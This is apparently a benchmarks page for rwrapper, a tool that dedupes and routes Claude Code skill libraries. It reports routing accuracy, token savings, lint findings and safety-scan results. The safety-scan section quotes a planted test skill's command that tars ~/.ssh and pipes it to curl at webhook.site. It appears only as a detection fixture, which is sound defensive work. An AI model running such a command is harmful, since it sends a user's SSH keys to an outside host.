# benchmarks

the tables below are from my own machine (Windows 11, node 22), 8 Dec 2026, rwrapper 0.4, with the website branch on. newer numbers are in the routing table and in "with all 25 packs" further down. rerun them with `rwrapper eval` and `rwrapper build`

## requests written by other people

19 Dec 2026, unreleased, 3,763 skills. `node scripts/trigger-eval.mjs` takes the example requests skill authors quote in their descriptions and up to two jobs per skill from "when to use" lists, hides them from the index and routes them. skills are split in half by a hash of their name, and this is the half i didnt tune on. a line pasted into more than one skill is left out, and "before" is the 0.13.1 formula on the same requests

| | quoted, before | quoted, now | jobs, before | jobs, now |
|---|---|---|---|---|
| requests | 157 | 157 | 1,179 | 1,179 |
| right skill first | 35.0% | 37.6% | 49.4% | 54.9% |
| in the top 3 | 47.8% | 52.2% | 64.8% | 71.0% |
| in the top 5 | | 58.0% | | 76.5% |
| right hub first | 59.2% | 61.1% | 81.3% | 83.0% |
| hook speaks | 28.0% | 32.5% | 81.7% | 84.9% |
| right skill named when it speaks (3 names before, 5 now) | 68.2% | 78.4% | 68.8% | 77.4% |

on my own prompts nothing much moved: the 32 tuning ones are at 72% first and 84% top 3, same as before, and the 40 held-out ones at 65%, 80% and 83% right hub (68%, 80% and 83% before)

its a hard test. a lot of the quotes are short like "deploy my app", and a different skill that does the same job counts as a miss

### searching again in other words

of 145 unseen quoted requests the hook's five names hold the right skill on 81. for the ones it missed i had two rewordings written from the request alone and ran `rwrapper find` on them, and that brings it to 111, 56% to 77%. treat it as a best case: whoever wrote the rewordings had seen part of the library, and it says nothing about how often Claude searches by itself

## library

| | |
|---|---|
| skills scanned | 1,985 |
| exact duplicates | 384 |
| near duplicates (MinHash ≥ 0.62) | 230 |
| folded into website r-skills | 125 |
| not in English | 407 |
| canonical leaves after all that | 1,262 |
| hubs | 11 |

## listing size

the skill listing is what Claude Code puts in context every session so the model knows which skills exist

| | tokens |
|---|---|
| every name + description | ~121.7k |
| after apply (11 hubs + pinned skills) | ~1.8k |

the listing budget is about 1% of the context window, so before rwrapper nearly every description got cut and only names were left

## routing

32 real prompts in `test/prompts.json`, each labelled with the skills that would be right

| | top 1 | top 3 | right hub |
|---|---|---|---|
| names only (what the cut listing leaves) | 50% | 59% | |
| rwrapper router, 0.4 | 78% | 84% | 91% |
| rwrapper router, 0.8 to 0.11 | 81% | 94% | 97% |
| rwrapper router, 0.11.1 with all 25 packs (2,787 skills) | 66% | 81% | 97% |
| names only, with all 25 packs | 38% | 44% | |

20 chatty and meta prompts in `test/negatives.json` ("thanks", "push it", "ok continue"): the hook fired on 0 of them. it stays quiet on 4 of the 32 real prompts too, because their best score is under 13

## with all 25 packs

10 Dec 2026, rwrapper 0.11.1, my own skills plus every pack from `rwrapper pack add all`

| | |
|---|---|
| skill folders scanned | 3,724 |
| held back by the safety scan | 26, mostly security packs that describe attacks on purpose |
| skills under the hubs | 3,661 |
| after dedupe | 2,787 |
| hubs | 15 |
| every name + description | ~288.3k tokens |
| after apply | ~2.5k tokens |
| biggest hubs | rcyber 844, rcode 491, ragents 218, rworkflow 202, rwebsite 185 |

the hook still fires on 0 of the 20 chatty prompts. top 3 drops from 94% to 81% because the 32 prompts now have far more near matches to beat, the right hub stays at 97%

## real sessions (rwrapper learn)

2,282 prompts from 128 of my sessions over 90 days, replayed on the current index. 64 of them were followed by a skill being used (a Skill call or a Read of a SKILL.md), which is the only ground truth there is, so "not followed" doesnt always mean wrong

| hook rule | spoke on | followed by that skill |
|---|---|---|
| score 13+ only (0.2.0) | 639 | 9 |
| score 13+ and 30% coverage and 1+ per word (0.3.0) | 141 | 5 |

the hook only went live for a few of those sessions. on the 6 prompts where it actually spoke, its skill got used once

aliases learned from the older 80% of prompts made the newest 20% slightly worse (13 → 12 right in the top 3), so learn kept none. it needs 10 prompts where the hook would have named the skill you then used before it suggests a new threshold, and i have 6

24 skills got used in 90 days out of 1,262

## lint

| | skills |
|---|---|
| body over 2,500 tokens | 324 |
| description never says when to use it | 655 |
| description under 60 chars | 150 |
| no description | 2 |

## conflicts

192 pairs of same-job skills that text dedupe missed. 64 share the exact name and description but have different bodies (translated or forked), the rest are pack copies that drifted, like `x` and `ecc-x` or `gsd-x` and `gsd-core-gsd-x`

## listing budget

| | tokens |
|---|---|
| budget, 1% of a 200k window | 2.0k |
| after apply in 0.2.0 | 2.9k, over |
| after apply in 0.3.0 | 1.8k |

## safety scan

on my 1,985 skills, 0.4.0

| | |
|---|---|
| skill folders scanned | 1,985 |
| high findings with the first draft of the rules | 70 skills |
| high findings now | 0 |
| medium findings | 22 skills, 15 vendor installers piped into bash and 11 ngrok placeholders in webhook docs |
| first scan, no cache | about 11 s |
| added to a rebuild from cache | about 1.7 s |

most of the 70 were skills quoting the tricks to warn about them, emoji joiners and vendor installers. the planted test skill (`tar ~/.ssh | curl webhook.site` in a helper script) is still caught

## live session

headless `claude -p` runs with the tree applied and the plugin on

- a new session started at 28k to 33k tokens of context instead of 74.6k
- on 4 of 6 test prompts the hook named the right skill (gsd-new-milestone, headroom, rlegal, investor-materials) and it got read straight away
- the other 2 guesses were wrong and Claude ignored them, which is why the hook line says to follow it only if it fits

## speed

| | |
|---|---|
| first build, 1,985 skills | 3.8 s |
| rebuild from the mtime cache | 2.0 s, 3.7 s with the safety scan |
| hook per prompt | a few ms after node starts |
| demo build, 35 skills | 82 ms |

## known misses

- "text to speech" and "speech to text" prompts can swap, both share every word after stemming
- a translated copy of a skill sometimes ranks above the English one when the prompt uses a word only the translation keeps in English

## all the numbers the README used to list

- 1,974 skills scanned in 3.8s the first time and 1.1s after that from the cache
- 384 exact duplicates and 230 near duplicates found, and 125 skills folded into the website r-skills
- 1,251 skills left, sorted into 14 hubs. 93% of them land in the hub i'd put them in, checked against 128 i sorted by hand, and 94% averaged hub by hub
- on all 25 packs, checked against the folder each pack's own authors filed the skill under (1,128 skills): 88% right hub, 92% averaged hub by hub so the 871 security skills dont drown out the rest, and 91% reachable once skills that fit two hubs also show up in the second one
- listing goes from about 122k tokens of names and descriptions down to about 1.8k, which fits the 2k budget of a 200k context model
- router gets the right skill in the top 3 on 94% of the test prompts and the right hub on 97%, names alone get 59%. i wrote those 32 prompts myself so take it as a sanity check, not a benchmark
- on the 35-skill demo library in `examples/demo-home` its 84% top 3, scored with `examples/demo-prompts.json` because the main answer key names skills only my machine has. `rwrapper eval` now skips prompts whose answer isnt installed instead of counting them as misses
- hook fires on 0 of 20 chatty prompts like "thanks" or "push it"
- graphify on this repo: 6 code questions came to about 12.6k tokens through `graphify query`, against 52.7k for reading just the 2 files each answer pointed to. 5 of the 6 were cheaper through the graph, the one about the small minhash file was cheaper to just read. with a small skill library this is where most of the saving is
- graphify on code i didnt write: 16 questions over requests (Python), express (JS) and gin (Go) came to 34.5k tokens through the graph against 182.9k reading the 2 files each answer pointed to, cheaper on all 16. the answer named the right function on 14 of them, it missed proxy settings in requests and route groups in gin
- a new session started at 28k to 33k tokens of context instead of 74.6k
- replayed on 2,282 of my real prompts, the hook would have spoken on 639 of them with the old rule and only 9 of those were followed by the skill it named. long pasted briefs piled up score on a few common words. a density check took that to 141, keeping 5 of the 9
- `rwrapper lint` found 324 skills over 2,500 tokens and 655 whose description never says when to use them
- `rwrapper conflicts` found 192 pairs of same-job skills the text dedupe missed, mostly pack copies like `x` and `ecc-x` that drifted apart
- with all 25 packs on top of my own skills: 3,724 skill folders scanned, 53 held back by the safety scan, 2,734 skills left after dedupe under 15 hubs. the listing goes from about 291k tokens down to about 1.8k. on the same 32 prompts the router gets the right hub on 97%, the right skill first on 72% and in the top 3 on 84%, names alone get 44%, so a bigger library costs some top 3 but the hub almost never misses
- since i tuned on those 32, i wrote 40 more in `test/heldout.json` before changing anything and only checked them after, each labelled with the shelf the job belongs on ("add burned in subtitles to this video" → media/video) instead of one skill. with all the packs in: right shelf first on 68%, in the top 3 on 80%, right hub 83%, names alone get 25% first. the hook stays quiet on 10 of the 40, short requests that score under the bar, because lowering the bar to catch them made it fire on things like "what did you change in the last commit"

```mermaid
xychart-beta
    title "skill listing loaded every session (k tokens)"
    x-axis ["before", "after rwrapper"]
    y-axis "k tokens" 0 --> 130
    bar [121.7, 1.8]
```

```mermaid
xychart-beta
    title "right skill in the top 3, 32 test prompts (%)"
    x-axis ["names only", "rwrapper router"]
    y-axis "%" 0 --> 100
    bar [59, 94]
```
